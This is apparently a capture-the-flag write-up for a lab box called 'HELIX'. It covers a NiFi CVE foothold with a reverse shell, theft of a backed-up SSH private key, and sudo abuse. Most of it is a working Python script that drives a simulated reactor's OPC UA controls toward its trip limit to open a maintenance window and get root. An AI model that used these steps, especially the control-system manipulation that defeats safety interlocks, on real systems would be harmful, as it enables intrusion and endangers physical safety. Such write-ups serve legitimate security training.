HELIX:


1. Initial Foothold (NiFi user)
Exploited CVE-2024-34468 via NiFi's ExecuteSQL processor.

Injected a malicious H2 SQL alias to gain code execution.

Received a reverse shell as nifi.

2. Lateral Movement to operator
Found a backup of the operator's SSH private key:

bash
ls /opt/nifi-1.21.0/support-bundles/
cat /opt/nifi-1.21.0/support-bundles/operator_id_ed25519.bak
Copied the key to Kali, set permissions (chmod 600), and connected:

bash
ssh -i operator_id_ed25519 operator@<TARGET_IP>
3. Enumeration & Privilege Escalation Path Discovery
Checked sudo privileges:

bash
sudo -l
# (root) NOPASSWD: /usr/local/sbin/helix-maint-console
Inspected the script:

bash
cat /usr/local/sbin/helix-maint-console
It only grants a root shell if /opt/helix/state/maintenance_window exists and contains a future UNIX timestamp.

The directory /opt/helix/state/ was owned by group helixsvc, which included plc and www-data, but not operator.

4. Discovering Reactor Control via OPC UA
Found the HMI page at http://127.0.0.1:8081/.

Noted the conditions for the maintenance window: Temp ≥ 295°C or Pressure ≥ 73 bar while TripActive = False.

Installed asyncua (already present) and enumerated the OPC UA server (opc.tcp://127.0.0.1:4840/helix/).

Key script – Browser to list all nodes:

bash
python3 /tmp/browse_all.py   # (recursive node dump)
Key script – Read current values:

bash
python3 /tmp/status.py
5. Manipulating Reactor State to Open the Window
Extracted the official operator guide from the encrypted PDF (operator1 password) to understand the exact procedure:

Switch Mode to MAINTENANCE

Enable TestOverride

Slowly ramp CalibrationOffset until temperature ≥ 295°C without triggering a trip (trip occurs at ~305°C).

Final automation script:

```
bash
cat > /tmp/final.py << 'EOF'
import asyncio, time, os
from asyncua import Client

async def main():
    client = Client('opc.tcp://127.0.0.1:4840/helix/')
    await client.connect()

    mode_node      = client.get_node("ns=2;i=12")
    override_node  = client.get_node("ns=2;i=13")
    offset_node    = client.get_node("ns=2;i=6")
    temp_node      = client.get_node("ns=2;i=4")
    trip_node      = client.get_node("ns=2;i=10")
    reset_node     = client.get_node("ns=2;i=14")

    # Clear any existing trip
    trip = await trip_node.read_value()
    if trip:
        await mode_node.write_value("NORMAL")
        await override_node.write_value(False)
        await offset_node.write_value(0.0)
        await asyncio.sleep(8)
        temp = await temp_node.read_value()
        if temp < 288:
            await reset_node.write_value(True)
            await asyncio.sleep(1)
            await reset_node.write_value(False)

    # Enter MAINTENANCE + TestOverride
    await mode_node.write_value("MAINTENANCE")
    await override_node.write_value(True)

    # Slowly ramp offset
    current = await offset_node.read_value()
    while True:
        temp = await temp_node.read_value()
        trip = await trip_node.read_value()
        print(f"Offset={current:.1f}  Temp={temp:.1f}°C  Trip={trip}")
        if trip:
            print("Trip triggered – reduce offset")
            current -= 1.0
            await offset_node.write_value(current)
            await asyncio.sleep(5)
            continue
        if temp >= 295.0:
            print("Reached target temperature")
            break
        current += 1.0
        await offset_node.write_value(current)
        await asyncio.sleep(4)

    # Wait for window file
    await asyncio.sleep(5)
    if os.path.isfile("/opt/helix/state/maintenance_window"):
        print("Window file created!")
    await client.disconnect()

asyncio.run(main())
EOF
python3 /tmp/final.py
```
After the script confirmed the file existed, we executed:

bash
sudo /usr/local/sbin/helix-maint-console
This spawned a root shell. The root flag was located at /root/root.txt.
